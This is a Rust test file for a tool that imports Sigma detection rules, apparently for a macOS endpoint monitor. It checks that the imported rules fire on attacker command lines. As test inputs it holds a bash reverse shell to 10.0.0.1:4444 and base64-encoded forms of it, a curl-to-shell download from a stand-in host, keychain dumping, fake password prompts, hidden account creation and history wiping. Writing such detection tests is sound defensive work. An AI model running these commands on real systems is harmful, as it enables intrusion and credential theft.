use std::collections::BTreeMap;
use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::OnceLock;

use chrono::{DateTime, Utc};
use nightjar_detect::{Engine, Rule};
use nightjar_proto::{Body, Event, ProcKey, Process, Signing};

struct Run {
    report: String,
    rules: BTreeMap<String, String>,
}

fn import(name: &str, extra: &[&str]) -> Run {
    let corpus = Path::new(env!("CARGO_MANIFEST_DIR")).join("tests/sigma");
    let out = PathBuf::from(env!("CARGO_TARGET_TMPDIR")).join(name);
    let _ = std::fs::remove_dir_all(&out);
    let res = Command::new(env!("CARGO_BIN_EXE_sigma-import")).arg("--out").arg(&out).args(extra).arg(&corpus).output().unwrap();
    assert!(res.status.success(), "{}", String::from_utf8_lossy(&res.stderr));
    let mut rules = BTreeMap::new();
    for e in std::fs::read_dir(&out).unwrap() {
        let p = e.unwrap().path();
        rules.insert(p.file_stem().unwrap().to_string_lossy().into_owned(), std::fs::read_to_string(&p).unwrap());
    }
    Run { report: String::from_utf8(res.stdout).unwrap(), rules }
}

fn default_run() -> &'static Run {
    static RUN: OnceLock<Run> = OnceLock::new();
    RUN.get_or_init(|| import("sigma-import-default", &[]))
}

fn rule(fragment: &str) -> String {
    let hits: Vec<_> = default_run().rules.iter().filter(|(id, _)| id.contains(fragment)).collect();
    assert_eq!(hits.len(), 1, "{fragment} should name exactly one converted rule");
    hits[0].1.clone()
}

fn proc(pid: i32, path: &str, parent: Option<&Process>) -> Process {
    Process {
        key: ProcKey::new(pid, 1),
        pid,
        ppid: parent.map(|x| x.pid).unwrap_or(1),
        parent: parent.map(|x| x.key.clone()),
        responsible: None,
        path: path.into(),
        uid: 501,
        euid: 501,
        start_time: None,
        tty: None,
        signing: Signing { signing_id: None, team_id: None, platform_binary: false, cdhash: None, adhoc: true },
    }
}

fn event(actor: &Process, seq: u64, body: Body) -> Event {
    Event {
        host: "lab".into(),
        seq,
        time: DateTime::<Utc>::from_timestamp(1_766_000_000 + seq as i64, 0).unwrap(),
        actor: actor.clone(),
        body,
    }
}

fn argv(s: &str) -> Vec<String> {
    s.split(' ').map(String::from).collect()
}

/// Starts `parent` with `parent_args`, then has it exec `path`; true when the child exec alerts.
fn exec_fires(yaml: &str, parent: (&str, &str), path: &str, args: &str, cwd: &str) -> bool {
    let mut eng = Engine::new(vec![Rule::parse(yaml).unwrap()]);
    let launchd = proc(1, "/sbin/launchd", None);
    let par = proc(100, parent.0, Some(&launchd));
    eng.evaluate(
        &event(&launchd, 1, Body::Exec { target: par.clone(), args: argv(parent.1), cwd: Some("/".into()), script: None }),
        1,
        &(),
    );
    let child = proc(200, path, Some(&par));
    let body = Body::Exec { target: child, args: argv(args), cwd: Some(cwd.into()), script: None };
    !eng.evaluate(&event(&par, 2, body), 2, &()).is_empty()
}

fn shell_exec(yaml: &str, path: &str, args: &str) -> bool {
    exec_fires(yaml, ("/bin/zsh", "-zsh"), path, args, "/Users/lab")
}

fn file_fires(yaml: &str, actor: &str, body: Body) -> bool {
    let mut eng = Engine::new(vec![Rule::parse(yaml).unwrap()]);
    let launchd = proc(1, "/sbin/launchd", None);
    !eng.evaluate(&event(&proc(300, actor, Some(&launchd)), 1, body), 1, &()).is_empty()
}

fn create(p: &str) -> Body {
    Body::FileCreate { path: p.into() }
}

#[test]
fn coverage_and_skip_reasons_are_reported() {
    let r = &default_run().report;
    assert!(r.contains("converted 18 of 25, skipped 7"), "{r}");
    let skips = [
        ("proc_creation_lnx_discovery_burst_count.yml", "timeframe"),
        ("proc_creation_lnx_sudo_as_root_user.yml", "unsupported field 'User'"),
        ("proc_creation_lnx_keywords_mimipenguin.yml", "keyword search"),
        ("proc_creation_win_certutil_download.yml", "product 'windows'"),
        ("proc_creation_macos_curl_lookahead.yml", "unsupported regex syntax"),
        ("proc_creation_macos_original_filename.yml", "unsupported field 'OriginalFileName'"),
        ("proc_creation_lnx_fieldref_parent_same.yml", "unsupported modifier 'fieldref'"),
    ];
    for (file, why) in skips {
        let line = r.lines().find(|l| l.contains(file)).unwrap_or_else(|| panic!("{file} missing from report"));
        assert!(line.starts_with("skip") && line.contains(why), "{line}");
    }
    assert!(r.contains("level informational has no Nightjar equivalent"), "{r}");
    assert!(r.contains("kept persistence, dropped defense_evasion"), "{r}");
}

#[test]
fn every_converted_rule_loads_and_carries_metadata() {
    let run = default_run();
    assert_eq!(run.rules.len(), 18);
    let mut parsed = Vec::new();
    for (id, yaml) in &run.rules {
        let r = Rule::parse(yaml).unwrap_or_else(|e| panic!("{id}: {e:#}\n{yaml}"));
        assert_eq!(&r.id, id);
        assert!(r.id.starts_with("sigma-"));
        assert!(r.description.contains("Imported from Sigma rule"), "{id}");
        assert!(!r.techniques.is_empty() && r.techniques.iter().all(|t| t.starts_with('T')), "{id}");
        assert!(!r.false_positives.is_empty(), "{id}");
        parsed.push(r);
    }
    let eng = Engine::new(parsed);
    assert_eq!(eng.rules().len(), 18);
    let r = Rule::parse(&rule("gatekeeper-disabled-via-spctl")).unwrap();
    assert_eq!(format!("{:?}", r.severity), "Low");
    let r = Rule::parse(&rule("bash-reverse-shell")).unwrap();
    assert_eq!(
        (format!("{:?}", r.severity), r.tactic.as_str(), r.techniques.clone()),
        ("Critical".into(), "execution", vec!["T1059.004".to_string()])
    );
    assert_eq!(r.references, vec!["https://github.com/swisskyrepo/PayloadsAllTheThings"]);
}

#[test]
fn osascript_password_prompt() {
    let y = rule("fake-password-prompt");
    assert!(shell_exec(
        &y,
        "/usr/bin/osascript",
        "osascript -e display dialog \"Update needs your password\" default answer \"\" with hidden answer"
    ));
    assert!(!shell_exec(&y, "/usr/bin/osascript", "osascript -e display dialog \"Build finished\""));
}

#[test]
fn xattr_condition_precedence() {
    let y = rule("quarantine-attribute-removed");
    assert!(shell_exec(&y, "/usr/bin/xattr", "xattr -d com.apple.quarantine /Applications/Tool.app"));
    assert!(shell_exec(&y, "/usr/bin/xattr", "xattr -cr /Applications/Tool.app"));
    assert!(!shell_exec(&y, "/usr/bin/xattr", "xattr -d com.apple.metadata:kMDItemWhereFroms report.pdf"));
    assert!(!shell_exec(&y, "/bin/echo", "echo -cr com.apple.quarantine"));
}

#[test]
fn plain_value_is_exact_and_case_insensitive() {
    let y = rule("keychain-dumped");
    assert!(shell_exec(&y, "/usr/bin/security", "security dump-keychain -d login.keychain-db"));
    assert!(shell_exec(&y, "/USR/BIN/Security", "security DUMP-KEYCHAIN"));
    assert!(!shell_exec(&y, "/usr/local/bin/security", "security dump-keychain -d"));
    assert!(!shell_exec(&y, "/usr/bin/security", "security find-certificate -a"));
}

#[test]
fn wildcards_become_anchored_regexes_that_cross_slashes() {
    let y = rule("launchctl-loads-property-list");
    assert!(shell_exec(&y, "/bin/launchctl", "launchctl load /tmp/com.update.agent.plist"));
    assert!(shell_exec(&y, "/bin/launchctl", "launchctl load -w /private/tmp/stage/a/b.plist"));
    assert!(shell_exec(&y, "/bin/launchctl", "LAUNCHCTL LOAD /TMP/X.PLIST"));
    assert!(!shell_exec(&y, "/bin/launchctl", "launchctl load /tmp/x.plist.bak"));
    assert!(!shell_exec(&y, "/bin/launchctl", "launchctl load /Library/LaunchAgents/com.vendor.plist"));
}

#[test]
fn sigma_regex_stays_case_sensitive() {
    let y = rule("base64-decoded-payload");
    assert!(shell_exec(&y, "/bin/sh", "sh -c echo ZWNobyBoaQ== | base64 -D | bash"));
    assert!(!shell_exec(&y, "/bin/sh", "sh -c echo ZWNobyBoaQ== | BASE64 -D | BASH"));
    assert!(!shell_exec(&y, "/bin/sh", "sh -c echo ZWNobyBoaQ== | base64 -D > out.txt"));
}

#[test]
fn not_filter_on_parent() {
    let y = rule("silent-screen-capture");
    assert!(exec_fires(&y, ("/bin/zsh", "zsh"), "/usr/sbin/screencapture", "screencapture -x /tmp/s.png", "/"));
    assert!(!exec_fires(
        &y,
        ("/System/Library/CoreServices/SystemUIServer.app/Contents/MacOS/SystemUIServer", "SystemUIServer"),
        "/usr/sbin/screencapture",
        "screencapture -x /tmp/s.png",
        "/"
    ));
    assert!(!exec_fires(&y, ("/bin/zsh", "zsh"), "/usr/sbin/screencapture", "screencapture /tmp/s.png", "/"));
}

#[test]
fn all_of_them() {
    let y = rule("hidden-local-account");
    assert!(shell_exec(&y, "/usr/bin/dscl", "dscl . -create /Users/support IsHidden 1"));
    assert!(!shell_exec(&y, "/usr/bin/dscl", "dscl . -create /Users/support UserShell /bin/zsh"));
}

#[test]
fn all_of_selections_and_not_one_of_filters() {
    let y = rule("office-application-spawns-shell");
    let word = ("/Applications/Microsoft Word.app/Contents/MacOS/Microsoft Word", "Microsoft Word");
    assert!(exec_fires(&y, word, "/bin/sh", "sh -c curl -s http://x.invalid/a | sh", "/"));
    assert!(!exec_fires(
        &y,
        word,
        "/bin/sh",
        "sh -c open /Library/Application Support/Microsoft/MAU2.0/Microsoft AutoUpdate.app",
        "/"
    ));
    assert!(!exec_fires(&y, ("/Applications/Safari.app/Contents/MacOS/Safari", "Safari"), "/bin/sh", "sh -c ls", "/"));
}

#[test]
fn one_of_selection_star_mixes_wildcards_and_regex() {
    let y = rule("shell-history-cleared");
    assert!(shell_exec(&y, "/bin/bash", "bash -c history -c"));
    assert!(shell_exec(&y, "/bin/rm", "rm -f /home/u/.bash_history"));
    assert!(shell_exec(&y, "/usr/bin/truncate", "TRUNCATE -s0 /root/.zsh_history"));
    assert!(!shell_exec(&y, "/bin/cat", "cat /root/.bash_history"));
    assert!(!shell_exec(&y, "/bin/rm", "rm -f /home/u/notes.txt"));
}

#[test]
fn contains_all() {
    let y = rule("bash-reverse-shell");
    assert!(shell_exec(&y, "/bin/bash", "bash -c bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"));
    assert!(!shell_exec(&y, "/bin/bash", "bash -c exec 3<>/dev/tcp/example.com/80"));
}

#[test]
fn base64offset_matches_every_alignment() {
    let y = rule("base64-encoded-reverse-shell");
    for enc in [
        "YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4wLjAuMS80NDQ0IDA+JjE=",
        "eGJhc2ggLWkgPiYgL2Rldi90Y3AvMTAuMC4wLjEvNDQ0NCAwPiYx",
        "eHliYXNoIC1pID4mIC9kZXYvdGNwLzEwLjAuMC4xLzQ0NDQgMD4mMQ==",
    ] {
        assert!(shell_exec(&y, "/bin/sh", &format!("sh -c echo {enc} | base64 -d | sh")), "{enc}");
    }
    assert!(!shell_exec(&y, "/bin/sh", "sh -c echo YmFzaCAtYyBscw== | base64 -d | sh"));
}

#[test]
fn image_and_current_directory() {
    let y = rule("binary-executed-from-temporary-directory");
    assert!(!shell_exec(&y, "/usr/bin/true", "true"));
    assert!(exec_fires(&y, ("/bin/bash", "bash"), "/tmp/payload", "./payload", "/tmp"));
    assert!(!exec_fires(&y, ("/bin/bash", "bash"), "/tmp/payload", "/tmp/payload", "/home/u"));
    assert!(!exec_fires(&y, ("/bin/bash", "bash"), "/private/tmp/payload", "./payload", "/private/tmp"));
}

#[test]
fn private_paths_flag_adds_the_macos_form() {
    let run = import("sigma-import-private", &["--private-paths"]);
    let y = run.rules.iter().find(|(id, _)| id.contains("binary-executed-from-temporary-directory")).unwrap().1;
    assert!(exec_fires(y, ("/bin/bash", "bash"), "/private/tmp/payload", "./payload", "/private/tmp"));
    assert!(exec_fires(y, ("/bin/bash", "bash"), "/tmp/payload", "./payload", "/tmp"));
    assert!(!exec_fires(y, ("/bin/bash", "bash"), "/private/var/payload", "./payload", "/private/tmp"));
}

#[test]
fn parent_command_line() {
    let y = rule("python-pty-upgrade");
    assert!(exec_fires(&y, ("/usr/bin/python3", "python3 -c import pty;pty.spawn(\"/bin/bash\")"), "/bin/bash", "/bin/bash", "/"));
    assert!(!exec_fires(&y, ("/usr/bin/python3", "python3 -c import pty;print(1)"), "/bin/bash", "/bin/bash", "/"));
    assert!(!exec_fires(&y, ("/usr/bin/Python3", "python3 -c import pty;pty.spawn(\"/bin/bash\")"), "/bin/bash", "/bin/bash", "/"));
}

#[test]
fn windash_expands_dash_styles() {
    let y = rule("powershell-core-encoded");
    assert!(shell_exec(&y, "/usr/bin/pwsh", "pwsh -NoProfile -enc SQBFAFgA"));
    assert!(shell_exec(&y, "/usr/bin/pwsh", "pwsh /EncodedCommand SQBFAFgA"));
    assert!(shell_exec(&y, "/usr/bin/pwsh", "pwsh \u{2013}enc SQBFAFgA"));
    assert!(!shell_exec(&y, "/usr/bin/pwsh", "pwsh -NoProfile -File update.ps1"));
}

#[test]
fn file_event_with_image_filter() {
    let y = rule("launch-agent-property-list-created");
    assert!(file_fires(&y, "/private/tmp/dropper", create("/Users/lab/Library/LaunchAgents/com.update.plist")));
    assert!(file_fires(
        &y,
        "/private/tmp/dropper",
        Body::FileRename { from: "/tmp/a".into(), to: "/Library/LaunchDaemons/com.x.plist".into() }
    ));
    assert!(!file_fires(&y, "/usr/sbin/installd", create("/Library/LaunchDaemons/com.vendor.plist")));
    assert!(!file_fires(&y, "/private/tmp/dropper", create("/Users/lab/Library/LaunchAgents/readme.txt")));
    assert!(!file_fires(&y, "/private/tmp/dropper", Body::FileDelete { path: "/Library/LaunchDaemons/com.x.plist".into() }));
}

#[test]
fn authorized_keys_write() {
    let y = rule("ssh-authorized-keys");
    assert!(file_fires(&y, "/bin/bash", Body::FileWrite { path: "/home/u/.ssh/authorized_keys".into() }));
    assert!(!file_fires(&y, "/usr/sbin/sshd", Body::FileWrite { path: "/home/u/.ssh/authorized_keys".into() }));
    assert!(!file_fires(&y, "/bin/bash", Body::FileWrite { path: "/home/u/.ssh/known_hosts".into() }));
}

#[test]
fn cased_modifier_is_case_sensitive() {
    let y = rule("tcc-database-written");
    let db = "/Library/Application Support/com.apple.TCC/TCC.db";
    assert!(file_fires(&y, "/private/tmp/x", create(db)));
    assert!(!file_fires(&y, "/System/Library/PrivateFrameworks/TCC.framework/Support/tccd", create(db)));
    assert!(file_fires(&y, "/System/Library/PrivateFrameworks/TCC.framework/Support/TCCD", create(db)));
}
